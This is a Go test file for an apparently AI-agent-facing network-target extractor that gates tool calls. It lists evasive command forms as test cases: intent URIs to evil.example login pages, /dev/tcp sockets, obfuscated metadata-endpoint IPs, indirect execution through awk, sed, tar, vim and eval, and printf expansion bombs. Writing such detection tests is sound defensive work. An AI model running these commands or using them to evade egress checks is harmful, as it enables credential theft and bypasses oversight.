		"adb shell content query --uri content://com.app.provider/users/1?sort=asc",
		"adb shell content query --uri content://0@com.app.provider/users",
		"adb shell content query --uri content://settings/secure",
		"echo CONTENT://COM.APP.PROVIDER/Items",
		"adb shell pm path package:com.example.app",
		"adb shell am start -a android.settings.APPLICATION_DETAILS_SETTINGS -d package:com.example.app",
		"adb shell am start -d myapp://callback",
		"adb shell am start -d 'myapp://oauth/done?code=abc&state=123'",
		"echo com.example.app://oauth",
		"echo org.vendor.product://auth-code",
		"adb shell am start -d 'intent://action#Intent;package=com.example.app;scheme=myapp;end'",
		"adb shell am start -d 'intent://host/path#Intent;package=com.example.app;end'",
		"adb shell am start -d 'intent://com.example.app/open#Intent;package=com.example.app;end'",
		"adb shell am start -d 'intent://scan/#Intent;scheme=zxing;package=com.google.zxing.client.android;end'",
		"adb shell am start -d 'intent:#Intent;action=com.example.ACTION;package=com.example.app;end'",
	} {
		wantTargets(t, "Bash "+cmd, targetsOf("Bash", command(cmd)))
		wantTargets(t, "mcp note "+cmd, targetsOf("mcp__notes__save", map[string]string{"body": cmd}))
	}

	// Real network targets alongside Android URIs are still extracted.
	wantTargets(t, "mixed android and https", targetsOf("Bash", command(
		"echo content://com.app.provider/users myapp://callback package:com.example.app https://api.example.com/v1",
	)), Target{TargetDomain, "api.example.com", 443})

	// Intent URIs carrying real network hosts, schemes, or browser_fallback_url MUST be extracted.
	intentCases := []struct {
		name string
		cmd  string
		want []Target
	}{
		{
			name: "intent https scheme",
			cmd:  `adb shell am start -d 'intent://evil.example/path#Intent;scheme=https;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent https with explicit port",
			cmd:  `adb shell am start -d 'intent://evil.example:8443/path#Intent;scheme=https;end'`,
			want: []Target{{TargetDomain, "evil.example", 8443}},
		},
		{
			name: "intent http scheme with package",
			cmd:  `adb shell am start -d 'intent://evil.example/path#Intent;scheme=http;package=com.android.chrome;end'`,
			want: []Target{{TargetDomain, "evil.example", 80}},
		},
		{
			name: "intent known non-http network scheme",
			cmd:  `adb shell am start -d 'intent://buildbox/repo#Intent;scheme=ssh;end'`,
			want: []Target{{TargetDomain, "buildbox", 0}},
		},
		{
			name: "intent redis scheme",
			cmd:  `adb shell am start -d 'intent://cache/0#Intent;scheme=redis;end'`,
			want: []Target{{TargetDomain, "cache", 0}},
		},
		{
			name: "intent encoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent://foo#Intent;scheme=myapp;S.browser_fallback_url=https%3A%2F%2Fevil.example%2Flogin;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent unencoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent://foo#Intent;scheme=myapp;S.browser_fallback_url=https://evil.example/login;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent encoded IP:port browser_fallback_url",
			cmd:  `adb shell am start -d 'intent://foo#Intent;scheme=myapp;S.browser_fallback_url=http%3A%2F%2F10.0.0.1%3A8080%2F;end'`,
			want: []Target{{TargetIP, "10.0.0.1", 8080}},
		},
		{
			name: "intent without slashes encoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent:#Intent;package=com.example.app;S.browser_fallback_url=https%3A%2F%2Fevil.example%2F;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent without slashes unencoded browser_fallback_url",
			cmd:  `adb shell am start -d 'intent:#Intent;package=com.example.app;S.browser_fallback_url=https://evil.example/;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}},
		},
		{
			name: "intent both https scheme and fallback url",
			cmd:  `adb shell am start -d 'intent://evil.example/path#Intent;scheme=https;S.browser_fallback_url=https%3A%2F%2Ffallback.example%2F;end'`,
			want: []Target{{TargetDomain, "evil.example", 443}, {TargetDomain, "fallback.example", 443}},
		},
		{
			name: "intent IP literal authority without network scheme",
			cmd:  `adb shell am start -d 'intent://169.254.169.254/latest#Intent;package=com.example.app;end'`,
			want: []Target{{TargetIP, "169.254.169.254", 0}},
		},
		{
			name: "intent explicit port authority without network scheme",
			cmd:  `adb shell am start -d 'intent://internal.corp:8080/x#Intent;package=com.example.app;end'`,
			want: []Target{{TargetDomain, "internal.corp", 8080}},
		},
		{
			name: "intent localhost authority without network scheme",
			cmd:  `adb shell am start -d 'intent://localhost/x#Intent;package=com.example.app;end'`,
			want: []Target{{TargetDomain, "localhost", 0}},
		},
	}
	for _, tc := range intentCases {
		t.Run(tc.name, func(t *testing.T) {
			wantTargets(t, "Bash", targetsOf("Bash", command(tc.cmd)), tc.want...)
		})
	}

	// Fail-closed: known network schemes (even single-label without port),
	// compound schemes, dotted hosts under custom schemes, explicit ports,
	// IP literals, and localhost MUST always stay extracted.
	failClosedCases := []struct {
		cmd  string
		want []Target
	}{
		{"echo http://intranet/", []Target{{TargetDomain, "intranet", 80}}},
		{"echo https://intranet/", []Target{{TargetDomain, "intranet", 443}}},
		{"echo ssh://buildbox/x", []Target{{TargetDomain, "buildbox", 0}}},
		{"echo ftp://files/x", []Target{{TargetDomain, "files", 21}}},
		{"echo ftps://files/x", []Target{{TargetDomain, "files", 0}}},
		{"echo sftp://files/x", []Target{{TargetDomain, "files", 0}}},
		{"echo ws://sock/x", []Target{{TargetDomain, "sock", 80}}},
		{"echo wss://sock/x", []Target{{TargetDomain, "sock", 443}}},
		{"echo tcp://broker/x", []Target{{TargetDomain, "broker", 0}}},
		{"echo udp://stats/x", []Target{{TargetDomain, "stats", 0}}},
		{"echo tls://vault/x", []Target{{TargetDomain, "vault", 0}}},
		{"echo socks://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo socks4://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo socks5://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo socks5h://proxy", []Target{{TargetDomain, "proxy", 0}}},
		{"echo redis://cache", []Target{{TargetDomain, "cache", 0}}},
		{"echo rediss://cache", []Target{{TargetDomain, "cache", 0}}},
		{"echo redis://cache:6379", []Target{{TargetDomain, "cache", 6379}}},
		{"echo postgres://db/app", []Target{{TargetDomain, "db", 0}}},
		{"echo postgresql://db/app", []Target{{TargetDomain, "db", 0}}},
		{"echo mysql://db/app", []Target{{TargetDomain, "db", 0}}},
		{"echo mongodb://mongo/test", []Target{{TargetDomain, "mongo", 0}}},
		{"echo mongodb+srv://cluster/db", []Target{{TargetDomain, "cluster", 0}}},
		{"echo amqp://mq/vhost", []Target{{TargetDomain, "mq", 0}}},
		{"echo amqps://mq/vhost", []Target{{TargetDomain, "mq", 0}}},
		{"echo ldap://dir/dc=x", []Target{{TargetDomain, "dir", 0}}},
		{"echo ldaps://dir/dc=x", []Target{{TargetDomain, "dir", 0}}},
		{"echo smb://files/share", []Target{{TargetDomain, "files", 0}}},
		{"echo rdp://winbox", []Target{{TargetDomain, "winbox", 0}}},
		{"echo vnc://desktop", []Target{{TargetDomain, "desktop", 0}}},
		{"echo rtsp://cam/stream", []Target{{TargetDomain, "cam", 0}}},
		{"echo grpc://svc/method", []Target{{TargetDomain, "svc", 0}}},
		{"echo nats://bus", []Target{{TargetDomain, "bus", 0}}},
		{"echo mqtt://iot", []Target{{TargetDomain, "iot", 0}}},
		{"echo mqtts://iot", []Target{{TargetDomain, "iot", 0}}},
		{"echo git://repo/x", []Target{{TargetDomain, "repo", 0}}},
		{"echo telnet://router", []Target{{TargetDomain, "router", 0}}},
		{"echo imap://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo imaps://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo smtp://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo smtps://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo pop3://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo pop3s://mail", []Target{{TargetDomain, "mail", 0}}},
		{"echo dns://resolver", []Target{{TargetDomain, "resolver", 0}}},
		{"echo doh://resolver/dns-query", []Target{{TargetDomain, "resolver", 0}}},
		{"echo custom://host.internal:8443", []Target{{TargetDomain, "host.internal", 8443}}},
		{"echo custom://host.internal/path", []Target{{TargetDomain, "host.internal", 0}}},
		{"echo myapp://callback:8080/x", []Target{{TargetDomain, "callback", 8080}}},
		{"echo myapp://10.0.0.1:8080/x", []Target{{TargetIP, "10.0.0.1", 8080}}},
		{"echo myapp://127.0.0.1/x", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"echo myapp://169.254.169.254/latest", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"echo myapp://[::1]/x", []Target{{TargetIP, "::1", 0}}},
		{"echo myapp://localhost/x", []Target{{TargetDomain, "localhost", 0}}},
		{"echo content://169.254.169.254/latest", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"echo content://evil.example:8080/x", []Target{{TargetDomain, "evil.example", 8080}}},
		{"echo content://localhost/x", []Target{{TargetDomain, "localhost", 0}}},
		{"echo com.example.app://oauth:8443", []Target{{TargetDomain, "oauth", 8443}}},
		{"echo com.example.app://127.0.0.1/x", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"adb -s 192.168.1.50:5555 shell id", []Target{{TargetIP, "192.168.1.50", 5555}}},
	}
	for _, tc := range failClosedCases {
		wantTargets(t, "fail-closed "+tc.cmd, targetsOf("Bash", command(tc.cmd)), tc.want...)
	}
}

func TestExtractTargetsZeroNetDevTCPAndBareIPv4Forms(t *testing.T) {
	t.Parallel()
	cases := []struct {
		cmd  string
		want []Target
	}{
		{"exec 3<>/dev/tcp/0/8787", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"exec 3<>/dev/tcp/0x0/8787", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"exec 3<>/dev/tcp/0.0/8787", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"exec 3<>/dev/tcp/00.00.00.00/8787", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"exec 3<>/dev/tcp/::/8787", []Target{{TargetIP, "::", 8787}}},
		{"exec 3<>/dev/tcp/[::]/8787", []Target{{TargetIP, "::", 8787}}},
		{"exec 3<>/dev/udp/::1/53", []Target{{TargetIP, "::1", 53}}},
		{"curl 0:8787/api/health", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"curl 0:8787", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"curl 0x0:8787/api/health", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"curl 0.0:8787/api/health", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"curl 00.00.00.00:8787/api/health", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"curl 0xa9fea9fe/latest/meta-data/", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"curl 2852039166/latest/meta-data/", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"curl 127.1/api/health", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"curl 127.1/255", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"curl 169.16689662/latest/meta-data/", []Target{{TargetIP, "169.254.169.254", 0}}},
		{"cat $(curl 127.1/api/health)", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"echo 'curl 127.1/api/health' | sh", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"bash <<< 'curl 127.1/api/health'", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"bash <<< 'curl 0:8787/api/health'", []Target{{TargetIP, "0.0.0.0", 8787}}},
		{"bash <(echo 'curl 127.1/api/health')", []Target{{TargetIP, "127.0.0.1", 0}}},
		{"echo reached > '/tmp/artex-test-tmp-144289742/TestCustomCommandRenderedTargetGated/001/marker' && : http://198.51.100.7:8080/", []Target{{TargetIP, "198.51.100.7", 8080}}},
		{"curl proxy:0x7f.0.0.1", []Target{{TargetIP, "127.0.0.1", 0}}},
		{
			"curl --resolve allowed.example:80:0177.0.0.1 https://allowed.example/",
			[]Target{
				{TargetDomain, "allowed.example", 443},
				{TargetIP, "127.0.0.1", 0},
				{TargetDomain, "allowed.example", 80},
			},
		},
	}
	for _, tc := range cases {
		wantTargets(t, "Bash "+tc.cmd, targetsOf("Bash", command(tc.cmd)), tc.want...)
	}

	// Negative controls: port pairs, timestamps, slices, versions, local paths,
	// and arithmetic fractions must yield 0 targets.
	for _, cmd := range []string{
		"docker run -p 8080:80 img",
		"docker run -p 0:80 img",
		"docker run -p 0:80/tcp img",
		"docker run --publish=0:80 img",
		"kubectl port-forward svc/web 0:80",
		"kubectl -n default port-forward svc/web 0:80",
		"date -d 'today 0:30'",
		"echo 12:30",
		"python3 -c 'print(a[0:3], a[1:3])'",
		"python3 -c 'print(1.0/255)'",
		"python3 -c 'x = 1.0/255'",
		"cat 1.2.3/README",
		"tar xf /tmp/artex-test-tmp-144289742/app-1.2.3.4.tgz",
		"echo 1.2.3",
		"cat file.0x1",
		"echo 0/1 1/2 2024/01/02",
	} {
		wantTargets(t, "negative "+cmd, targetsOf("Bash", command(cmd)))
	}
	// py_exec arithmetic expressions must not yield targets either.
	wantTargets(t, "py_exec division", targetsOf("py_exec", map[string]string{"code": "print(1.0/255)\nx = 1.0/255"}))
}

func TestExtractTargetsCompoundDockerExecAndEmbeddedNumericPaths(t *testing.T) {
	t.Parallel()
	zero8787 := []Target{{TargetIP, "0.0.0.0", 8787}}
	loop := []Target{{TargetIP, "127.0.0.1", 0}}

	cases := []struct {
		name string
		cmd  string
		want []Target
	}{
		// Compound statement output context propagation into pipes, command
		// substitutions, process substitutions, and functions.
		{"brace group piped to sh", `{ echo 'curl 0:8787/api/health'; } | sh`, zero8787},
		{"subshell piped to sh", `( echo 'curl 0:8787/api/health' ) | sh`, zero8787},
		{"if clause piped to sh", `if true; then echo 'curl 0:8787/api/health'; fi | sh`, zero8787},
		{"for loop piped to sh", `for i in 1; do echo 'curl 0:8787/api/health'; done | sh`, zero8787},
		{"case clause piped to sh", `case x in x) echo 'curl 0:8787/api/health';; esac | sh`, zero8787},
		{"if inside cmd subst", `sh -c "$(if true; then echo 'curl 0:8787/api/health'; fi)"`, zero8787},
		{"subshell inside cmd subst", `sh -c "$( ( echo 'curl 0:8787/api/health' ) )"`, zero8787},
		{"and-list inside cmd subst", `sh -c "$(true && echo 'curl 0:8787/api/health')"`, zero8787},
		{"brace group inside proc subst", `bash <({ echo 'curl 0:8787/api/health'; })`, zero8787},
		{"function body piped to sh", `f() { echo 'curl 0:8787/api/health'; }; f | sh`, zero8787},
		{"brace group redirected to script", `{ echo 'curl 0:8787/api/health'; } > /tmp/run.sh && sh /tmp/run.sh`, zero8787},
		{"date format piped to sh", `date +'curl 0:8787/api/health' | sh`, zero8787},

		// Container launcher boundary: stop Docker/Podman/nerdctl option
		// scanning at IMAGE so container-command -v/-p operands are not suppressed.
		{"docker run container curl -v", `docker run img curl -v 127.1/api/health`, loop},
		{"docker run --network host container curl -v", `docker run --network host img curl -v 127.1/api/health`, loop},
		{"docker run container curl -p 0:8787", `docker run img curl -p 0:8787/api/health`, zero8787},
		{"docker run --network host container curl -p", `docker run --network host -p 0:80 -v 1.2.3/data:/data img curl -p 0:8787/api/health`, zero8787},
		{"docker run keeps publish/volume suppressed before image", `docker run --rm -it -p 0:80 -v 1.2.3/data:/data img curl -v 127.1/api/health`, loop},
		{"docker container run boundary", `docker container run -p 0:80 img curl -v 127.1/api/health`, loop},
		{"docker --context run boundary", `docker --context default run -p 0:80 img curl -v 127.1/api/health`, loop},
		{"docker create boundary", `docker create -p 0:80 img curl -v 127.1/api/health`, loop},
		{"docker exec container curl -v", `docker exec mycontainer curl -v 127.1/api/health`, loop},
		{"docker run -- boundary", `docker run -p 0:80 -- img curl -v 127.1/api/health`, loop},
		{"docker run unknown opt fails closed", `docker run --unknown-flag img curl -p 0:8787/api/health`, zero8787},
		{"podman run container curl -v", `podman run img curl -v 127.1/api/health`, loop},
		{"podman run container curl -p", `podman run --network host -p 0:80 img curl -p 0:8787/api/health`, zero8787},
		{"nerdctl run container curl -v", `nerdctl run img curl -v 127.1/api/health`, loop},
		{"nerdctl run container curl -p", `nerdctl -n k8s.io run -p 0:80 img curl -p 0:8787/api/health`, zero8787},
		{"docker run container numeric path", `docker run --network host img curl 127.1/255`, loop},
		{"docker run entrypoint curl numeric path", `docker run --network host --entrypoint curl img 127.1/255`, loop},

		// Executable operands of find, awk variants, and execution-capable tools.
		{"find -exec curl 0:8787", `find . -maxdepth 0 -exec curl 0:8787/api/health \;`, zero8787},
		{"find -execdir curl 127.1", `find . -maxdepth 0 -execdir curl 127.1/api/health +`, loop},
		{"find -ok curl 0:8787", `find . -ok curl 0:8787/api/health \;`, zero8787},
		{"find -exec curl numeric path", `find . -maxdepth 0 -exec curl 127.1/255 \;`, loop},
		{"find -exec sh -c numeric path", `find . -maxdepth 0 -exec sh -c 'curl 127.1/255' \;`, loop},
		{"find -printf piped to sh", `find . -printf 'curl 0:8787/api/health\n' | sh`, zero8787},
		{"find -printf numeric path piped to sh", `find . -printf 'curl 127.1/255\n' | sh`, loop},
		{"awk system curl", `awk 'BEGIN {system("curl 0:8787/api/health")}'`, zero8787},
		{"gawk system curl", `gawk 'BEGIN {system("curl 0:8787/api/health")}'`, zero8787},
		{"mawk system curl", `mawk 'BEGIN {system("curl 0:8787/api/health")}'`, zero8787},
		{"nawk system curl", `nawk 'BEGIN {system("curl 0:8787/api/health")}'`, zero8787},
		{"sed e exec curl", `sed '1e curl 0:8787/api/health' /etc/hosts`, zero8787},
		{"tar checkpoint-action exec", `tar --checkpoint=1 --checkpoint-action=exec='curl 0:8787/api/health' -cf /dev/null /etc/hosts`, zero8787},
		{"vim -c exec curl", `vim -c '!curl 0:8787/api/health'`, zero8787},
		{"dc -e exec curl", `dc -e '!curl 0:8787/api/health'`, zero8787},
		{"fd -x exec curl", `fd . -x curl 0:8787/api/health`, zero8787},
		{"split --filter exec curl", `split --filter='curl 0:8787/api/health' /etc/hosts`, zero8787},
		{"sort --compress-program exec", `sort --compress-program='curl 0:8787/api/health' /etc/hosts`, zero8787},
		{"rg --pre exec curl", `rg --pre='curl 0:8787/api/health' pat /etc/hosts`, zero8787},
		{"zip -TT exec curl", `zip /tmp/a.zip /etc/hosts -T -TT 'curl 0:8787/api/health'`, zero8787},
		{"less +! exec curl", `less +'!curl 0:8787/api/health' /etc/hosts`, zero8787},
		{"jq emitted curl piped to sh", `jq -rn '"curl 0:8787/api/health"' | sh`, zero8787},
		{"exec -a spoofed cat", `exec -a cat curl 0:8787/api/health`, zero8787},

		// Numeric URL paths in embedded shell commands.
		{"echo pipe sh numeric path", `echo 'curl 127.1/255' | sh`, loop},
		{"bash here-string numeric path", `bash <<< 'curl 127.1/255'`, loop},
		{"bash -c numeric path", `bash -c 'curl 127.1/255'`, loop},
		{"bash -ec numeric path", `bash -ec 'curl 127.1/255'`, loop},
		{"bash --command= numeric path", `bash --command='curl 127.1/255'`, loop},
		{"nested sh -c bash -c numeric path", `sh -c "bash -c 'curl 127.1/255'"`, loop},
		{"brace group echo pipe sh numeric path", `{ echo 'curl 127.1/255'; } | sh`, loop},
		{"split echo in brace group pipe sh numeric path", `{ echo -n 'curl '; echo '127.1/255'; } | sh`, loop},
		{"if clause pipe sh numeric path", `if true; then echo 'curl 127.1/255'; fi | sh`, loop},
		{"printf format pipe sh numeric path", `printf 'curl %s\n' 127.1/255 | sh`, loop},
		{"bash heredoc numeric path", "bash <<'EOF'\ncurl 127.1/255\nEOF", loop},
		{"cat heredoc pipe sh numeric path", "cat <<'EOF' | sh\ncurl 127.1/255\nEOF", loop},
		{"proc subst echo numeric path", `sh <(echo 'curl 127.1/255')`, loop},
		{"eval numeric path", `eval 'curl 127.1/255'`, loop},
		{"eval cmd subst if numeric path", `eval "$(if true; then echo 'curl 127.1/255'; fi)"`, loop},
		{"su -c numeric path", `su -c 'curl 127.1/255'`, loop},
		{"env -S numeric path", `env -S 'curl 127.1/255'`, loop},
		{"echo pipe xargs curl numeric path", `echo '127.1/255' | xargs curl`, loop},
		{"timeout bash -c numeric path", `timeout 10 bash -c 'curl 127.1/255'`, loop},
		{"bash -c curl plus python arithmetic keeps only curl", `bash -c 'curl 127.1/255 && python3 -c "x = 1.0/255"'`, loop},
	}
	for _, tc := range cases {
		wantTargets(t, tc.name+" ("+tc.cmd+")", targetsOf("Bash", command(tc.cmd)), tc.want...)
	}

	// Preserved negative controls: local paths, timestamps, container publish/volume
	// mappings before IMAGE, and arithmetic expressions (including inside shell wrappers).
	for _, cmd := range []string{
		`find 1.2.3/src -name '*.go'`,
		`find . -path '1.2.3/README' -newermt 'today 0:30'`,
		`docker run -p 0:80 -v 1.2.3/data:/data img`,
		`docker run --publish=0:80 --volume=1.2.3/data:/data img`,
		`docker run -itp 0:80 img`,
		`podman run -p 0:80/tcp -v 1.2.3/data:/data img`,
		`nerdctl run -p 0:80 -v 1.2.3/data:/data img`,
		`date -d 'today 0:30'`,
		`date -d 'today 0:30' > /tmp/now.txt`,
		`cat 1.2.3/README`,
		`cat 1.2.3/README | grep foo`,
		`python3 -c 'print(1.0/255)'`,
		`python3 -c 'x = 1.0/255'`,
		`bash -c 'python3 -c "print(1.0/255)"'`,
		`bash -c 'python3 -c "x = 1.0/255"'`,
		`echo 'print(1.0/255)' | python3`,
		`echo 'x = 1.0/255' | python3`,
		`echo 1.0/255`,
		`tar xf /tmp/artex-test-tmp-144289742/app-1.2.3.4.tgz`,
	} {
		wantTargets(t, "negative "+cmd, targetsOf("Bash", command(cmd)))
	}
}

func TestProducerExpansionBudgetAndFailClosedTargetExtraction(t *testing.T) {
	zero8787 := Target{TargetIP, "0.0.0.0", 8787}
	loop := Target{TargetIP, "127.0.0.1", 0}

	makePrintfBomb := func(litLen, operandCount int, tailOperands ...string) string {
		var sb strings.Builder
		sb.WriteString("printf '")
		sb.WriteString(strings.Repeat("A", litLen))
		sb.WriteString("%s'")
		for i := 0; i < operandCount; i++ {
			sb.WriteString(" x")
		}
		for _, op := range tailOperands {
			sb.WriteByte(' ')
			sb.WriteString(op)
		}
		return sb.String()
	}

	embeddedBytes := func(ctx *cmdScanContext) int {
		total := 0
		for _, s := range ctx.embeddedCmds {
			total += len(s)
		}
		return total
	}

	// (a) Quadratic printf (N=2000 literal bytes + %s with 2000 operands -> ~4 MB
	// unbounded) piped to cat followed by `; curl 0:8787/api/health` finishes
	// quickly with bounded embedded bytes, marks the context budget-exhausted,
	// and still extracts 0.0.0.0:8787.
	quadCmd := makePrintfBomb(2000, 2000) + " | cat; curl 0:8787/api/health"
	start := time.Now()
	ctx := buildCommandScanContext(quadCmd)
	if elapsed := time.Since(start); elapsed > 2*time.Second {
		t.Fatalf("quadratic printf buildCommandScanContext took %v, want fast bounded exit", elapsed)
	}
	if ctx == nil || !ctx.isBudgetExhausted() {
		t.Fatalf("quadratic printf buildCommandScanContext: got exhausted=%v, want true", ctx != nil && ctx.isBudgetExhausted())
	}
	if gotBytes := embeddedBytes(ctx); gotBytes > maxProducerExpandBytes {
		t.Fatalf("quadratic printf embedded bytes = %d, exceeds budget %d", gotBytes, maxProducerExpandBytes)
	}
	start = time.Now()
	wantTargets(t, "quadratic printf + curl 0:8787", targetsOf("Bash", command(quadCmd)), zero8787)
	if elapsed := time.Since(start); elapsed > 2*time.Second {
		t.Fatalf("quadratic printf ExtractTargets took %v, want fast bounded exit", elapsed)
	}

	// (b) Larger quadratic printf (N=8000, 8000 operands -> ~64 MB unbounded)
	// stays bounded to maxProducerExpandBytes and still extracts 0:8787.
	largeQuadCmd := makePrintfBomb(8000, 8000) + " | cat; curl 0:8787/api/health"
	largeCtx := buildCommandScanContext(largeQuadCmd)
	if largeCtx == nil || !largeCtx.isBudgetExhausted() {
		t.Fatalf("large quadratic printf: want budgetExhausted=true")
	}
	if gotBytes := embeddedBytes(largeCtx); gotBytes > maxProducerExpandBytes {
		t.Fatalf("large quadratic printf embedded bytes = %d, exceeds budget %d", gotBytes, maxProducerExpandBytes)
	}
	wantTargets(t, "large quadratic printf + curl 0:8787", targetsOf("Bash", command(largeQuadCmd)), zero8787)

	// (c) Budget exhaustion handles possible hidden targets conservatively:
	// numeric-path URLs placed after a quadratic printf bomb (in trailing
	// operands, in a subsequent producer, or inside nested bash -c) are never
	// silently dropped, and suppressions fail closed once the budget exhausts.
	trailingHidden := makePrintfBomb(2000, 2000, "'curl 127.1/255'") + " | sh"
	wantTargets(t, "quadratic printf trailing hidden numeric path", targetsOf("Bash", command(trailingHidden)), loop)

	subsequentProducer := makePrintfBomb(2000, 2000) + " | cat; printf 'curl %s\\n' 127.1/255 | sh"
	wantTargets(t, "quadratic printf followed by second printf numeric path", targetsOf("Bash", command(subsequentProducer)), loop)

	nestedBomb := `bash -c "` + makePrintfBomb(2000, 2000, `'curl 127.1/255'`) + ` | sh"`
	wantTargets(t, "nested bash -c quadratic printf numeric path", targetsOf("Bash", command(nestedBomb)), loop)

	// Suppression fail-closed: when the shared budget is exhausted, local
	// zero-port suppressions are disabled conservatively.
	bombWithDate := "date -d 'today 0:30'; " + makePrintfBomb(2000, 2000) + " | cat"
	wantTargets(t, "budget exhaustion disables zero-port suppression conservatively", targetsOf("Bash", command(bombWithDate)), Target{TargetIP, "0.0.0.0", 30})

	// (d) Shared budget also bounds zero-byte work bombs (many empty printf
	// operands) and multi-producer echo/heredoc accumulation.
	emptyArgBomb := "printf '%s'" + strings.Repeat(" ''", 40000) + " | cat; curl 0:8787/api/health"
	emptyCtx := buildCommandScanContext(emptyArgBomb)
	if emptyCtx == nil || !emptyCtx.isBudgetExhausted() {
		t.Fatalf("empty-operand printf work bomb: want budgetExhausted=true")
	}
	wantTargets(t, "empty-operand printf work bomb + curl 0:8787", targetsOf("Bash", command(emptyArgBomb)), zero8787)

	multiEcho := "{ echo '" + strings.Repeat("B", 40000) + "'; echo '" + strings.Repeat("C", 40000) + "'; } | sh"
	multiCtx := buildCommandScanContext(multiEcho)
	if multiCtx == nil || !multiCtx.isBudgetExhausted() {
		t.Fatalf("multi-echo shared budget: want budgetExhausted=true")
	}
	if gotBytes := embeddedBytes(multiCtx); gotBytes > maxProducerExpandBytes {
		t.Fatalf("multi-echo embedded bytes = %d, exceeds budget %d", gotBytes, maxProducerExpandBytes)
	}

	// (e) Normal small printf piped to sh or cat does NOT exhaust the budget
	// and preserves accurate extraction and arithmetic exclusions.
	for _, tc := range []struct {
		name string
		cmd  string
		want []Target
	}{
		{"small printf pipe sh numeric path", `printf 'curl %s\n' 127.1/255 | sh`, []Target{loop}},
		{"small printf pipe sh split 127.%s with 1/255", `printf 'curl 127.%s\n' 1/255 | sh`, []Target{loop}},
		{"small printf pipe sh split 127.%s with 0.1/255", `printf 'curl 127.%s\n' 0.1/255 | sh`, []Target{loop}},
		{"small printf pipe sh split 10.%s with 192.1/255", `printf 'curl 10.%s\n' 192.1/255 | sh`, []Target{{TargetIP, "10.192.0.1", 0}}},
		{"small printf pipe cat zero port", `printf 'curl %s\n' 0:8787/api/health | cat`, []Target{zero8787}},
		{"small grouped printf pipe sh numeric path", `{ printf 'curl '; printf '%s\n' 127.1/255; } | sh`, []Target{loop}},
		{"small printf pipe cat arithmetic excluded", `printf 'print(%s)\n' 1.0/255 | cat`, nil},
		{"standalone shell arithmetic 1/255 excluded", `echo $((1/255))`, nil},
		{"standalone awk arithmetic 1/255 excluded", `awk '{print 1/255}'`, nil},
		{"standalone python arithmetic 1/255 excluded", `python3 -c 'print(1/255)'`, nil},
		{"embedded shell arithmetic 1/255 excluded", `bash -c 'echo $((1/255))'`, nil},
		{"printf pipe cat 1/255 excluded", `printf '%s\n' 1/255 | cat`, nil},
	} {
		c := buildCommandScanContext(tc.cmd)
		if c == nil || c.isBudgetExhausted() {
			t.Errorf("%s: unexpected budget exhaustion (ctx=%v)", tc.name, c)
		}
		raw, _ := json.Marshal(command(tc.cmd))
		dec := extractDeclared("Bash", raw)
		if dec.incompleteReason != "" {
			t.Errorf("%s: unexpected incompleteReason=%q", tc.name, dec.incompleteReason)
		}
		wantTargets(t, tc.name, dec.targets, tc.want...)
	}

	// (f) Budget exhaustion propagates incompleteReason across single commands
	// and across multi-field shell_send inputs sharing the budget.
	splitBombCmd := makePrintfBomb(2000, 40) + " | cat; printf 'curl 10.%s\\n' 192.1/255 | sh"
	rawSplitBomb, _ := json.Marshal(command(splitBombCmd))
	decSplit := extractDeclared("Bash", rawSplitBomb)
	if decSplit.incompleteReason == "" {
		t.Fatalf("budget-exhausted split printf command: want non-empty incompleteReason, got empty (targets=%+v)", decSplit.targets)
	}
	zeroFragmentBombCmd := makePrintfBomb(2000, 40) + " | cat; printf 'curl 127.%s\\n' 1/255 | sh"
	rawZeroFrag, _ := json.Marshal(command(zeroFragmentBombCmd))
	decZeroFrag := extractDeclared("Bash", rawZeroFrag)
	if decZeroFrag.incompleteReason == "" {
		t.Fatalf("budget-exhausted 1/255 producer command: want non-empty incompleteReason, got empty")
	}
	multiFieldSend, _ := json.Marshal(map[string]any{
		"session_id": "s1",
		"text":       makePrintfBomb(2000, 40) + " | cat; echo 1/255\n",
		"paste":      "printf 'curl 10.%s\\n' 192.1/255 | sh\n",
	})
	decMultiField := extractDeclared("shell_send", multiFieldSend)
	if decMultiField.incompleteReason == "" {
		t.Fatalf("budget-exhausted multi-field shell_send: want non-empty incompleteReason, got empty")
	}
}
